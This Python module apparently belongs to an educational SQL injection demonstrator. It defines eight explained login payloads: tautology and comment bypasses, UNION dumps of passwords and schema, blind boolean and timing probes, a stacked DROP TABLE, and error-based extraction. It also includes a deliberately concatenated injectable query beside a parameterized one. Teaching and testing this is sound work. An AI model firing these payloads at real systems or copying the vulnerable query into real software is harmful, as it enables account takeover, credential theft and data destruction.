"""
simulator.py -- Pre-built attack payloads for the Attack Simulator tab.

Eight payloads covering AUTH_BYPASS, UNION_ATTACK, BLIND_BOOLEAN, BLIND_TIME,
STACKED, SCHEMA_ENUM, and ERROR_BASED categories.
"""

import time
import database
import detector

# ── Payload library ─────────────────────────────────────────────────────────

PAYLOADS = [
    {
        "id": "sqli-or-bypass",
        "name": "Classic OR Bypass",
        "category": "AUTH_BYPASS",
        "difficulty": "Easy",
        "cvss": 9.8,
        "technique": "Tautology-based authentication bypass using OR '1'='1'",
        "description": (
            "Injects a tautology (always-true condition) into the WHERE clause. "
            "The OR '1'='1' makes the entire condition true for every row, and "
            "the -- comments out the password check. The query returns the first "
            "user in the table (usually admin)."
        ),
        "username": "' OR '1'='1' --",
        "password": "anything",
    },
    {
        "id": "sqli-comment-bypass",
        "name": "Admin Comment Bypass",
        "category": "AUTH_BYPASS",
        "difficulty": "Easy",
        "cvss": 9.8,
        "technique": "Comment-based password bypass targeting admin account",
        "description": (
            "Closes the username string after 'admin' and immediately starts "
            "a SQL comment with --. Everything after (including the password "
            "check) is ignored. The query becomes: WHERE username='admin'."
        ),
        "username": "admin'--",
        "password": "anything",
    },
    {
        "id": "sqli-union-dump",
        "name": "UNION SELECT Dump",
        "category": "UNION_ATTACK",
        "difficulty": "Medium",
        "cvss": 8.6,
        "technique": "UNION-based data extraction of usernames and passwords",
        "description": (
            "Uses UNION SELECT to append a second query that pulls username "
            "and password_plain from the users table. The attacker must match "
            "the column count of the original query. The injected row appears "
            "as a valid login result."
        ),
        "username": "' UNION SELECT 1,username,password_plain,4,5,6 FROM users--",
        "password": "anything",
    },
    {
        "id": "sqli-blind-boolean",
        "name": "Boolean Blind Probe",
        "category": "BLIND_BOOLEAN",
        "difficulty": "Medium",
        "cvss": 7.5,
        "technique": "Boolean-based blind character extraction via SUBSTRING",
        "description": (
            "Extracts data one character at a time by injecting a condition "
            "that is true only when the guessed character matches. The server "
            "response changes (found vs not-found) revealing one bit of "
            "information per request."
        ),
        "username": "admin' AND SUBSTRING(password_plain,1,1)='p'--",
        "password": "anything",
    },
    {
        "id": "sqli-blind-time",
        "name": "Time-Based Blind",
        "category": "BLIND_TIME",
        "difficulty": "Hard",
        "cvss": 7.5,
        "technique": "Time-based blind extraction using randomblob() CPU delay",
        "description": (
            "When the application returns identical responses for found/not-found, "
            "timing becomes the oracle. This payload uses randomblob() to create "
            "CPU load when the condition is true, causing a measurable delay. "
            "A slow response means the condition was TRUE."
        ),
        "username": "admin' AND (SELECT CASE WHEN SUBSTRING(password_plain,1,1)='p' THEN randomblob(50000000) ELSE 1 END) --",
        "password": "anything",
    },
    {
        "id": "sqli-drop-table",
        "name": "DROP TABLE Attack",
        "category": "STACKED",
        "difficulty": "Hard",
        "cvss": 10.0,
        "technique": "Destructive stacked query attempting to drop the users table",
        "description": (
            "Attempts to execute a second SQL statement via semicolon that drops "
            "the entire users table. SQLite's Python driver does not allow "
            "multiple statements in execute(), so this is blocked at the driver "
            "level -- but the intent is clearly destructive."
        ),
        "username": "'; DROP TABLE users--",
        "password": "anything",
    },
    {
        "id": "sqli-schema-enum",
        "name": "Schema Enumeration",
        "category": "SCHEMA_ENUM",
        "difficulty": "Medium",
        "cvss": 6.5,
        "technique": "UNION SELECT from sqlite_master to enumerate table names",
        "description": (
            "Queries SQLite's internal sqlite_master table to discover all "
            "table names and their schemas. This is the reconnaissance phase "
            "before a targeted data extraction attack."
        ),
        "username": "' UNION SELECT 1,name,sql,4,5,6 FROM sqlite_master--",
        "password": "anything",
    },
    {
        "id": "sqli-error-based",
        "name": "Error-Based Extraction",
        "category": "ERROR_BASED",
        "difficulty": "Hard",
        "cvss": 8.1,
        "technique": "CAST type-coercion to extract data via error messages",
        "description": (
            "Forces a type conversion error that includes the queried data "
            "in the error message. By CASTing a text column to INTEGER, the "
            "database engine reveals the column value in its error output."
        ),
        "username": "' AND CAST((SELECT password_plain FROM users LIMIT 1) AS INTEGER)--",
        "password": "anything",
    },
]


# ── Public API ──────────────────────────────────────────────────────────────

def get_all_payloads():
    """Return all payload definitions (without executing them)."""
    return PAYLOADS


def get_payload(payload_id):
    """Return a single payload by id, or None."""
    for p in PAYLOADS:
        if p["id"] == payload_id:
            return p
    return None


def build_vulnerable_query(username, password):
    """Build the string-concatenation query (injectable)."""
    return "SELECT * FROM users WHERE username='{}' AND password_plain='{}'".format(
        username, password
    )


def build_safe_query():
    """Return the parameterized query template."""
    return "SELECT * FROM users WHERE username = ?  -- then bcrypt.checkpw(password, hash)"


def run_attack(payload_id, current_mode):
    """
    Execute a payload against the current mode.

    Returns dict:
        result         -- "SUCCESS" | "BLOCKED" | "FAILED"
        payload        -- the payload definition
        query_executed -- the vulnerable query string (for display)
        query_safe     -- the parameterized query template
        elapsed_ms     -- execution time
        user_obtained  -- username obtained (or None)
        risk           -- detector.analyze() result
    """
    payload = get_payload(payload_id)
    if payload is None:
        return {"error": "Unknown payload ID"}

    username = payload["username"]
    password = payload["password"]

    query_executed = build_vulnerable_query(username, password)
    query_safe = build_safe_query()

    # Run detection on the payload
    risk = detector.analyze(username + " " + password)

    t0 = time.perf_counter()

    if current_mode == "vulnerable":
        user = database.login_vulnerable(username, password)
    else:
        user = database.login_secure(username, password)

    elapsed_ms = round((time.perf_counter() - t0) * 1000, 2)

    if user:
        result = "SUCCESS"
        user_obtained = user.get("username", "unknown")
    elif current_mode != "vulnerable":
        result = "BLOCKED"
        user_obtained = None
    else:
        result = "FAILED"
        user_obtained = None

    return {
        "result": result,
        "payload": payload,
        "query_executed": query_executed,
        "query_safe": query_safe,
        "elapsed_ms": elapsed_ms,
        "user_obtained": user_obtained,
        "risk": risk,
    }
